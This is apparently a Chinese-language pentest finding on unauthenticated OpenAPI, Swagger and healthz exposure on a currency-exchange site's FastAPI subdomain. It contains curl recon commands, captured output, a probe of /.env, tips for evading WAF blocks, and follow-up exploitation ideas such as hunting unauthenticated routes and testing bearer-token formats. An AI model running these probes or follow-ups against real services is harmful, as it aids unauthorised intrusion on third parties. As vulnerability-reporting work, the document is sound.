# FastAPI /openapi.json 未授权测绘（换汇站 currencies 子域实例）

## 0. 结论

FastAPI/Starlette + uvicorn 应用的 **OpenAPI 文档面整组零鉴权暴露**：`/openapi.json`、`/docs`（Swagger UI）、`/redoc`、以及 `/healthz`。
泄露的是**运行时真实接口契约**，不是静态猜测：

- 全部路径与 HTTP 方法
- 每个操作的 `security` 声明（本例 `/v1/rates/*` 为 `HTTPBearer`，`/healthz` 无鉴权）
- 参数名 / 位置 / 类型 / 正则约束（可直接用来构造合法请求，避开 422）
- `/healthz` 回显内部数据刷新时刻 `commercialAsOf` 与 `stale` 状态 —— 可推断数据管道节奏与运维窗口

数据面（受保护业务接口）通常仍正确返回 401，因此**危害是「精确攻击图纸」而非数据读取**，定级 low；但它把后续定向验证的搜索空间从「盲猜路径」压缩到「照单点菜」，侦察价值高。

## 1. 前置条件

- API 子域公网可达（本例 DNS 直连 443，无需代理）
- 零账号 / 零 Cookie / 零 Authorization
- 只用只读 GET；串行 ≥1s
- **必须直连**：`curl -sS -k --noproxy '*'`。走 mitm 代理会改写 `content-length` 或 TLS 中断 → 得出「文档面关闭」的假阴性

## 2. 复现步骤

```bash
H=https://currencies.<主域>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 1) 主判据
curl -sS -k --noproxy '*' -A "$UA" -o openapi.json \
  -w 'HTTP=%{http_code} SIZE=%{size_download} CT=%{content_type}\n' "$H/openapi.json"
```

实测回显（2730B）：

```json
{"openapi":"3.1.0",
 "info":{"title":"2change Currency Rates","version":"1.0.0"},
 "paths":{
   "/healthz":{"get":{...}},
   "/v1/rates/commercial":{"get":{"security":[{"HTTPBearer":[]}],
       "parameters":[{"name":"at","in":"query","schema":{"type":"string","format":"date-time"}}]}},
   "/v1/rates/raw":{"get":{"security":[{"HTTPBearer":[]}]}},
   "/v1/rates/history":{"get":{"security":[{"HTTPBearer":[]}],
       "parameters":[{"name":"currency_from","schema":{"pattern":"^[A-Z][A-Z0-9_]{1,11}$"}},
                     {"name":"currency_to","schema":{"pattern":"^[A-Z][A-Z0-9_]{1,11}$"}},
                     {"name":"days","schema":{"minimum":1,"maximum":30,"default":1}},
                     {"name":"method","schema":{"pattern":"^(cash)?$"}}]}}},
 "components":{"securitySchemes":{"HTTPBearer":{"type":"http","scheme":"bearer"}}}}
```

```bash
# 2) 解析成「路由 + 鉴权 + 参数约束」清单
python3 - <<'PY'
import json
d=json.load(open('openapi.json'))
print(d['info'], d.get('components',{}).get('securitySchemes'))
for p,ops in d['paths'].items():
    for m,o in ops.items():
        if m in ('get','post','put','delete','patch'):
            print(m.upper(), p, 'sec=',o.get('security'),
                  'params=',[(x['name'],x.get('in'),x.get('schema')) for x in o.get('parameters',[])])
PY

# 3) 交互式文档面
curl -sS -k --noproxy '*' -o /dev/null -w '/docs %{http_code} %{content_type} %{size_download}\n'  "$H/docs"    # 200 text/html 1021
curl -sS -k --noproxy '*' -o /dev/null -w '/redoc %{http_code} %{content_type} %{size_download}\n' "$H/redoc"  # 200 text/html 903

# 4) 内部状态泄露
curl -sS -k --noproxy '*' "$H/healthz"
# {"status":"ok","commercialAsOf":"2026-11-12T15:31:15.427467+00:00","stale":false}

# 5) 数据面对照（定级必做）
curl -sS -k --noproxy '*' -i "$H/v1/rates/raw"   # 401 {"detail":"Invalid bearer token"}
curl -sS -k --noproxy '*' -i "$H/.env"           # 404 / 22B {"detail":"Not Found"}
```

## 3. 判据

| 观察 | 结论 |
|---|---|
| `/openapi.json` 200 + body 含 `"openapi"` 与 `"paths"` | 成立（真实运行时资源） |
| `/docs`、`/redoc` 200 text/html | 可交互调试面，攻击者可浏览器内直接打受保护接口 |
| `/healthz` 200 且含 `commercialAsOf` / `stale` | 内部数据管道时间戳泄露，可推断刷新节奏 |
| 受保护路由带 `security:[{"HTTPBearer":[]}]` | 该路由**理论上**有鉴权；重点看是否有同族路由缺该声明 |
| 数据面 401、不存在路径 404/22B | 排除「统一伪造 200」与「数据已泄露」，定级 low |

## 4. 后续利用方向

1. **逐路由比对 `security` 声明**：FastAPI 的全局依赖只在声明处生效，自研路由常漏挂 —— `server`/`internal`/`test`/`debug` 前缀最可疑。
2. 用泄露的 `pattern`/`minimum`/`maximum` 直接构造合法参数，避免 422 噪声，提高定向验证效率。
3. `/healthz` 的 `commercialAsOf` 变化频率可用于判断「数据新鲜度」，在价格篡改类验证中作为对照时间点。
4. `/docs` 上的 Authorize 按钮可快速试错 token 格式（HTTPBearer 是否接受空/泛型 JWT）。

## 5. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| `/openapi.json` 404 | 生产环境常设 `docs_url=None, openapi_url=None`；改探 `/api/openapi.json`、`/v1/openapi.json`、`/openapi.yaml`、`/v3/api-docs`、`/swagger-ui.html`、`/swagger/v1/swagger.json` |
| 根路径 404 | FastAPI 无根路由属正常，**不代表服务不存在**；先看 `/docs`、`/healthz`、`server: uvicorn` 响应头 |
| 403 / Cloudflare 挑战页 / TLS EOF | 走了代理或被 WAF 拦；换 `--noproxy '*'` 直连、换 UA |
| 200 但 body 是统一 HTML | 前端反代 fallback（SPA catch-all），不是真规范；校验 `content-type` 是否为 `application/json` |
| 401 就放弃 | 文档面与数据面是两套开关，文档泄露本身即有侦察价值 |

## 6. 检索词

FastAPI、Starlette、uvicorn、openapi.json、swagger、/docs、/redoc、healthz、HTTPBearer、securitySchemes、接口蓝图、未鉴权、信息泄露、参数正则、currencies、汇率、换汇、Caddy